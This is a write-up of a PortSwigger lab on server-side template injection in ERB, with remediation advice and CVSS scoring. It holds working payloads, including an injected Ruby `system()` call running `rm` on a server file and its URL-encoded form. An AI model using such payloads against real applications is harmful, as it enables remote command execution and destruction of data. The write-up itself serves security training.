# Title: Basic Server-Side Template Injection (SSTI) in ERB Template Engine

**Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic

## Description

The application is vulnerable to Server-Side Template Injection (SSTI) using the ERB (Embedded Ruby) template engine. User-supplied input is embedded directly into a template expression without sanitization. ERB uses `<%= expression %>` syntax to evaluate Ruby expressions, which allows an attacker to execute arbitrary Ruby code on the server, including OS commands.

## Steps to Exploit

1. Browse the application and identify a parameter whose value is reflected in the response (e.g., a `message` parameter).
2. Test for SSTI by injecting a mathematical expression: `<%= 7*7 %>`
3. Observe that the page renders `49`, confirming template injection.
4. Inject a Ruby `system()` call to execute an OS command.
5. URL-encode the payload and submit it.
6. Observe that the file is deleted and the lab is solved.

## Proof of Concept

**Step 1 — Confirm SSTI:**

```
<%= 7*7 %>
```

Response renders: `49`

**Step 2 — Execute OS command to delete the target file:**

```
<%= system("rm /home/carlos/morale.txt") %>
```

**URL-encoded payload:**

```
?message=<%25%3d+system("rm+/home/carlos/morale.txt")+%25>
```

The file `/home/carlos/morale.txt` is deleted, confirming arbitrary command execution.

## Impact

- Arbitrary code execution on the server via template injection.
- Full compromise of the underlying operating system.
- Read, modify, or delete arbitrary files on the server.
- Potential for reverse shell and lateral movement.
- Complete loss of confidentiality, integrity, and availability.

## Mitigation / Remediation

1. Never pass user input directly into template expressions.
2. Use logic-less templates or sandboxed template engines.
3. Implement strict server-side input validation and sanitization.
4. Apply the principle of least privilege to the application's OS user.

## CVSS Score

**CVSS v3.1 Score: 9.8 (Critical)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification

| Metric | Value | Rationale |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a URL parameter |
| Attack Complexity | Low | No special conditions required |
| Privileges Required | None | No authentication needed |
| User Interaction | None | No victim interaction required |
| Scope | Unchanged | Impact on the target server |
| Confidentiality Impact | High | Arbitrary file read via OS commands |
| Integrity Impact | High | Arbitrary file deletion/modification |
| Availability Impact | High | System processes and files can be destroyed |
